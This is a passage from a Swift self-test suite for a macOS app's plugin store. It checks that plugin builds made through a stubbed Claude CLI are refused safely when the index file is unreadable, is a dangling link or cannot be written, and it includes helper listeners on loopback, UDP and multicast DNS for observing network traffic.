        try require(try rig.indexBytes() == before && !rig.versionExists("leave-countdown", 2), "the fix wrote nothing")
        try require(rig.said.count == 1, "one refusal line: \(rig.said)")
    }

    @MainActor static func haloUnreadableIndex(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        let file = rig.pluginsFolder.appendingPathComponent("index.json")
        let before = try rig.indexBytes()
        try FileManager.default.setAttributes([.posixPermissions: 0o000], ofItemAtPath: file.path)
        defer { try? FileManager.default.setAttributes([.posixPermissions: 0o600], ofItemAtPath: file.path) }
        try require((try? Data(contentsOf: file)) == nil, "the index file cannot be read here")
        let reopened = try rig.reopen()
        rig.said.removeAll()
        try rig.answer(haloAnswer(id: "water", name: "물 마시기"))
        try require(reopened.handle("물 마시기 플러그인 만들어줘"), "the build request is taken")
        await reopened.settle()
        try require(try rig.childCalls().count == 1, "the build was refused before the child ran")
        try require(rig.pluginFolders() == ["leave-countdown"], "no bundle file was written: \(rig.pluginFolders())")
        try require(rig.said.count == 1, "one refusal line: \(rig.said)")
        try FileManager.default.setAttributes([.posixPermissions: 0o600], ofItemAtPath: file.path)
        try require(try rig.indexBytes() == before, "the index file is kept byte for byte")
        let aside = try FileManager.default.contentsOfDirectory(atPath: rig.pluginsFolder.path).filter { $0.hasPrefix("index.corrupt-") }
        try require(aside.isEmpty, "an unreadable file is not set aside: \(aside)")
    }

    @MainActor static func haloDanglingIndex(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        let file = rig.pluginsFolder.appendingPathComponent("index.json")
        let target = rig.root.appendingPathComponent("restored-elsewhere/index.json").path
        try FileManager.default.removeItem(at: file)
        try FileManager.default.createSymbolicLink(atPath: file.path, withDestinationPath: target)
        let store = HaloPluginStore(directory: rig.pluginsFolder)
        try require(store.unreadable && !store.setAside, "a dangling link is unreadable, not set aside")
        try await haloRequireRefused(store, try HaloPluginCheck.answer(try haloAnswer(version: 2), pin: .init(id: "leave-countdown", base: 1, version: 2)), base: 1)
        try require(try FileManager.default.destinationOfSymbolicLink(atPath: file.path) == target, "the link is unchanged")
        try require(!FileManager.default.fileExists(atPath: target), "nothing was written through the link")
    }

    @MainActor static func haloFailedSetAside(_ rig: HaloPluginsRig) async throws {
        guard getuid() != 0 else { throw HaloCouldNotRun(why: "root can rename inside a read-only folder") }
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        let broken = Data("{\"plugins\": {".utf8)
        let file = rig.pluginsFolder.appendingPathComponent("index.json")
        try broken.write(to: file)
        try FileManager.default.setAttributes([.posixPermissions: 0o500], ofItemAtPath: rig.pluginsFolder.path)
        let store = HaloPluginStore(directory: rig.pluginsFolder)
        try FileManager.default.setAttributes([.posixPermissions: 0o700], ofItemAtPath: rig.pluginsFolder.path)
        try require(store.unreadable && !store.setAside, "a failed set-aside is unreadable, never reported as set aside")
        try await haloRequireRefused(store, try HaloPluginCheck.answer(try haloAnswer(id: "water", name: "물 마시기"), pin: nil), base: nil)
        try require(try rig.indexBytes() == broken, "the undecodable bytes are kept at the index path")
        let aside = try FileManager.default.contentsOfDirectory(atPath: rig.pluginsFolder.path).filter { $0.hasPrefix("index.corrupt-") }
        try require(aside.isEmpty && rig.pluginFolders() == ["leave-countdown"], "nothing moved, no bundle written: \(aside)")
    }

    @MainActor static func haloIndexFlushed(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        try require(try rig.entry("leave-countdown").current == 1, "the index file holds the new index")
        let names = try FileManager.default.contentsOfDirectory(atPath: rig.pluginsFolder.path)
        try require(!names.contains { $0.hasSuffix(".tmp") }, "no temp file is left beside it: \(names)")
        let file = rig.pluginsFolder.appendingPathComponent("index.json")
        if let protection = protectionClass(file), protection != 0 {
            try require(protection == ProtectedFile.untilFirstUnlock, "index.json is class C, readable by path while locked")
        }
    }

    @MainActor static func haloIndexWriteFails(_ rig: HaloPluginsRig) async throws {
        try await rig.build(haloAnswer(), "퇴근 카운트다운 플러그인 만들어줘")
        let before = try rig.indexBytes()
        let store = HaloPluginStore(directory: rig.pluginsFolder, writeIndex: { _, _ in throw POSIXError(.ENOSPC) })
        let old = await store.current()
        do {
            _ = try await store.commit(try HaloPluginCheck.answer(try haloAnswer(version: 2), pin: .init(id: "leave-countdown", base: 1, version: 2)), base: 1)
            throw CheckError.failed("a commit whose index write failed was accepted")
        } catch let refusal as HaloRefusal { try require(refusal == .storeFailed, "refused as a failed store write: \(refusal)") }
        try require(await store.current() == old && old.plugins["leave-countdown"]?.current == 1, "current() still returns the old index")
        try require(try rig.indexBytes() == before, "the index file bytes are unchanged")
    }

    static func haloRequireRefused(_ store: HaloPluginStore, _ bundle: HaloBundle, base: Int?) async throws {
        do {
            _ = try await store.commit(bundle, base: base)
            throw CheckError.failed("a commit over an unreadable index was accepted")
        } catch let refusal as HaloRefusal {
            try require(refusal == .said(HaloPluginStore.unreadableLine), "refused with the unreadable line: \(refusal)")
        }
    }

    static func haloAnswerObject(id: String = "leave-countdown", name: String = "퇴근 카운트다운", version: Int = 1,
                                 manifest extra: [String: Any] = [:], html: String = #"<div id="left">퇴근까지</div>"#,
                                 css: String = "body{margin:0;font:12px -apple-system}",
                                 js: String = "eve.subscribe(s => { document.getElementById('left').textContent = s.state.leave || '시간을 알려 주세요' })")
        -> [String: Any] {
        var manifest: [String: Any] = ["id": id, "name": name, "version": version, "author": "alex",
                                       "slots": ["composer"], "reads": [String](), "network": false]
        for (key, value) in extra { manifest[key] = value }
        return ["plugin.json": manifest, "board.html": html, "board.css": css, "board.js": js]
    }

    static func haloAnswer(id: String = "leave-countdown", name: String = "퇴근 카운트다운", version: Int = 1,
                           manifest extra: [String: Any] = [:], html: String? = nil, css: String? = nil, js: String? = nil) throws -> String {
        var object = haloAnswerObject(id: id, name: name, version: version, manifest: extra)
        if let html { object["board.html"] = html }
        if let css { object["board.css"] = css }
        if let js { object["board.js"] = js }
        return try haloJSON(object)
    }

    static func haloJSON(_ object: [String: Any]) throws -> String {
        String(decoding: try JSONSerialization.data(withJSONObject: object, options: [.sortedKeys]), as: UTF8.self)
    }

    static let haloFakeClaude = #"""
#!/usr/bin/env python3
import json,os,sys,time
here=os.path.dirname(os.path.abspath(__file__))
args=sys.argv[1:]
prompt=sys.stdin.read()
with open(os.path.join(here,'calls.jsonl'),'a') as f:
    f.write(json.dumps({'args':args,'cwd':os.getcwd(),'files':sorted(os.listdir('.')),'prompt':prompt},ensure_ascii=False)+'\n')
session=args[args.index('--session-id')+1]
print(json.dumps({'type':'system','subtype':'init','session_id':session}),flush=True)
delay=os.path.join(here,'delay')
if os.path.exists(delay): time.sleep(float(open(delay).read()))
answer=open(os.path.join(here,'answer.txt'),encoding='utf-8').read()
print(json.dumps({'type':'result','subtype':'success','is_error':False,'session_id':session,'result':answer},ensure_ascii=False),flush=True)
"""#
}

struct HaloCouldNotRun: Error { let why: String }

@MainActor final class HaloPluginsRig {
    let root: URL, support: URL, pluginsFolder: URL, fake: URL
    var said: [String] = []
    private let failWrites = OSAllocatedUnfairLock(initialState: false)
    var failIndexWrites: Bool {
        get { failWrites.withLock { $0 } }
        set { failWrites.withLock { $0 = newValue } }
    }
    private(set) var plugins: HaloPlugins!

    init() throws {
        root = FileManager.default.temporaryDirectory.appendingPathComponent("darvis-halo-plugins-\(UUID())", isDirectory: true)
        support = root.appendingPathComponent("support", isDirectory: true)
        pluginsFolder = support.appendingPathComponent("plugins", isDirectory: true)
        fake = root.appendingPathComponent("fake-claude.py")
        try FileManager.default.createDirectory(at: support, withIntermediateDirectories: true)
        try Data(SelfTest.haloFakeClaude.utf8).write(to: fake)
        try FileManager.default.setAttributes([.posixPermissions: 0o700], ofItemAtPath: fake.path)
        plugins = try open()
    }

    private func open() throws -> HaloPlugins {
        let failWrites = self.failWrites
        let store = HaloPluginStore(directory: pluginsFolder, writeIndex: { data, url in
            if failWrites.withLock({ $0 }) { throw CocoaError(.fileWriteOutOfSpace) }
            try ProtectedFile.replace(url, with: data, protectionClass: ProtectedFile.untilFirstUnlock)
        })
        let writer = HaloPluginBuilder.claudeChild(executable: fake, support: support, log: ProcessLog(directory: root, name: "halo-build"))
        let center = HaloPlugins(store: store, writer: writer, say: { [weak self] line in self?.said.append(line) })
        center.loadNow()
        return center
    }

    func reopen() throws -> HaloPlugins { plugins = try open(); return plugins }

    func answer(_ text: String, delay: Double? = nil) throws {
        try Data(text.utf8).write(to: root.appendingPathComponent("answer.txt"))
        let file = root.appendingPathComponent("delay")
        if let delay { try Data(String(delay).utf8).write(to: file) } else { try? FileManager.default.removeItem(at: file) }
    }

    func build(_ answer: String, _ words: String) async throws {
        try self.answer(answer)
        try require(plugins.handle(words), "taken: \(words)")
        await plugins.settle()
    }

    func childCalls() throws -> [[String: Any]] {
        guard let text = try? String(contentsOf: root.appendingPathComponent("calls.jsonl"), encoding: .utf8) else { return [] }
        return text.split(separator: "\n").compactMap { try? JSONSerialization.jsonObject(with: Data($0.utf8)) as? [String: Any] }
    }

    func index() throws -> HaloPluginIndex { try HaloPluginIndex.decode(try indexBytes()) }
    func indexBytes() throws -> Data { try Data(contentsOf: pluginsFolder.appendingPathComponent("index.json")) }
    func entry(_ id: String) throws -> HaloPluginIndex.Entry {
        guard let entry = try index().plugins[id] else { throw CheckError.failed("no index entry \(id)") }
        return entry
    }
    func versionExists(_ id: String, _ version: Int) -> Bool {
        FileManager.default.fileExists(atPath: pluginsFolder.appendingPathComponent("\(id)/\(version)/plugin.json").path)
    }
    func pluginFolders() -> [String] {
        ((try? FileManager.default.contentsOfDirectory(atPath: pluginsFolder.path)) ?? []).filter { !$0.hasPrefix(".") && !$0.hasSuffix(".json") }.sorted()
    }
    func snapshot(_ id: String, _ version: Int) throws -> [String: Data] {
        let folder = pluginsFolder.appendingPathComponent("\(id)/\(version)")
        var files: [String: Data] = [:]
        for name in try FileManager.default.contentsOfDirectory(atPath: folder.path) { files[name] = try Data(contentsOf: folder.appendingPathComponent(name)) }
        return files
    }
    func close() { try? FileManager.default.removeItem(at: root) }
}

private func realpath(_ path: String) -> String {
    guard let resolved = Darwin.realpath(path, nil) else { return path }
    defer { free(resolved) }
    return String(cString: resolved)
}

final class LoopbackListener: @unchecked Sendable {
    let port: UInt16
    private let socket: Int32
    private let lock = NSLock()
    private var count = 0
    private var lines: [String] = []
    private var closed = false
    var connections: Int { lock.withLock { count } }
    var requests: [String] { lock.withLock { lines } }

    init() throws {
        let fd = Darwin.socket(AF_INET, SOCK_STREAM, 0)
        guard fd >= 0 else { throw CheckError.failed("socket") }
        var address = sockaddr_in()
        address.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        address.sin_family = sa_family_t(AF_INET)
        address.sin_addr.s_addr = inet_addr("127.0.0.1")
        address.sin_port = 0
        let bound = withUnsafePointer(to: &address) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { bind(fd, $0, socklen_t(MemoryLayout<sockaddr_in>.size)) } }
        guard bound == 0, listen(fd, 16) == 0 else { Darwin.close(fd); throw CheckError.failed("bind/listen") }
        var length = socklen_t(MemoryLayout<sockaddr_in>.size)
        _ = withUnsafeMutablePointer(to: &address) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { getsockname(fd, $0, &length) } }
        port = UInt16(bigEndian: address.sin_port)
        socket = fd
        Thread.detachNewThread { [self] in
            while true {
                let client = accept(fd, nil, nil)
                if client < 0 { return }
                lock.withLock { count += 1 }
                var timeout = timeval(tv_sec: 1, tv_usec: 0)
                setsockopt(client, SOL_SOCKET, SO_RCVTIMEO, &timeout, socklen_t(MemoryLayout<timeval>.size))
                var buffer = [UInt8](repeating: 0, count: 512)
                let n = recv(client, &buffer, buffer.count, 0)
                let line = n > 0 ? String(decoding: buffer[0..<n], as: UTF8.self).split(separator: "\r\n").first.map(String.init) ?? "" : "(no request)"
                lock.withLock { lines.append(line) }
                Darwin.close(client)
            }
        }
    }

    func close() {
        let first = lock.withLock { () -> Bool in defer { closed = true }; return !closed }
        if first { shutdown(socket, SHUT_RDWR); Darwin.close(socket) }
    }
}

final class LoopbackUDPListener: @unchecked Sendable {
    let port: UInt16
    private let socket: Int32
    private let lock = NSLock()
    private var count = 0
    private var closed = false
    var packets: Int { lock.withLock { count } }

    init() throws {
        let fd = Darwin.socket(AF_INET, SOCK_DGRAM, 0)
        guard fd >= 0 else { throw CheckError.failed("udp socket") }
        var address = sockaddr_in()
        address.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        address.sin_family = sa_family_t(AF_INET)
        address.sin_addr.s_addr = inet_addr("127.0.0.1")
        let bound = withUnsafePointer(to: &address) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { bind(fd, $0, socklen_t(MemoryLayout<sockaddr_in>.size)) } }
        guard bound == 0 else { Darwin.close(fd); throw CheckError.failed("udp bind") }
        var length = socklen_t(MemoryLayout<sockaddr_in>.size)
        _ = withUnsafeMutablePointer(to: &address) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { getsockname(fd, $0, &length) } }
        port = UInt16(bigEndian: address.sin_port)
        socket = fd
        Thread.detachNewThread { [self] in
            var buffer = [UInt8](repeating: 0, count: 2048)
            while recv(fd, &buffer, buffer.count, 0) >= 0 { lock.withLock { count += 1 } }
        }
    }

    func close() {
        let first = lock.withLock { () -> Bool in defer { closed = true }; return !closed }
        if first { shutdown(socket, SHUT_RDWR); Darwin.close(socket) }
    }
}

final class MulticastDNSListener: @unchecked Sendable {
    private let socket: Int32
    private let lock = NSLock()
    private var packets: [Data] = []
    private var closed = false

    init() throws {
        let fd = Darwin.socket(AF_INET, SOCK_DGRAM, 0)
        guard fd >= 0 else { throw CheckError.failed("mdns socket") }
        var on: Int32 = 1
        setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &on, socklen_t(MemoryLayout<Int32>.size))
        setsockopt(fd, SOL_SOCKET, SO_REUSEPORT, &on, socklen_t(MemoryLayout<Int32>.size))
        var address = sockaddr_in()
        address.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        address.sin_family = sa_family_t(AF_INET)
        address.sin_addr.s_addr = INADDR_ANY
        address.sin_port = UInt16(5353).bigEndian
        let bound = withUnsafePointer(to: &address) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { bind(fd, $0, socklen_t(MemoryLayout<sockaddr_in>.size)) } }
        var joined = 0
        var interfaces: UnsafeMutablePointer<ifaddrs>?
        if getifaddrs(&interfaces) == 0 {
            var next = interfaces
            while let item = next {
                if let address = item.pointee.ifa_addr, address.pointee.sa_family == UInt8(AF_INET) {
                    let local = UnsafeRawPointer(address).assumingMemoryBound(to: sockaddr_in.self).pointee.sin_addr
                    var group = ip_mreq(imr_multiaddr: in_addr(s_addr: inet_addr("224.0.0.251")), imr_interface: local)
                    if setsockopt(fd, IPPROTO_IP, IP_ADD_MEMBERSHIP, &group, socklen_t(MemoryLayout<ip_mreq>.size)) == 0 { joined += 1 }
                }
                next = item.pointee.ifa_next
            }
            freeifaddrs(interfaces)
        }
        guard bound == 0, joined > 0 else { Darwin.close(fd); throw CheckError.failed("mdns bind/join (\(errno))") }
        socket = fd
        Thread.detachNewThread { [self] in
            var buffer = [UInt8](repeating: 0, count: 9000)
            while true {
                let n = recv(fd, &buffer, buffer.count, 0)
                if n < 0 { return }
                let packet = Data(buffer[0..<n])
                lock.withLock { packets.append(packet) }
            }
        }
    }

    var total: Int { lock.withLock { packets.count } }

    func heard(_ token: String) -> Int {
        let needle = Data(token.utf8)
        return lock.withLock { packets.filter { $0.range(of: needle) != nil }.count }
    }

    func close() {
        let first = lock.withLock { () -> Bool in defer { closed = true }; return !closed }
        if first { shutdown(socket, SHUT_RDWR); Darwin.close(socket) }
    }
}
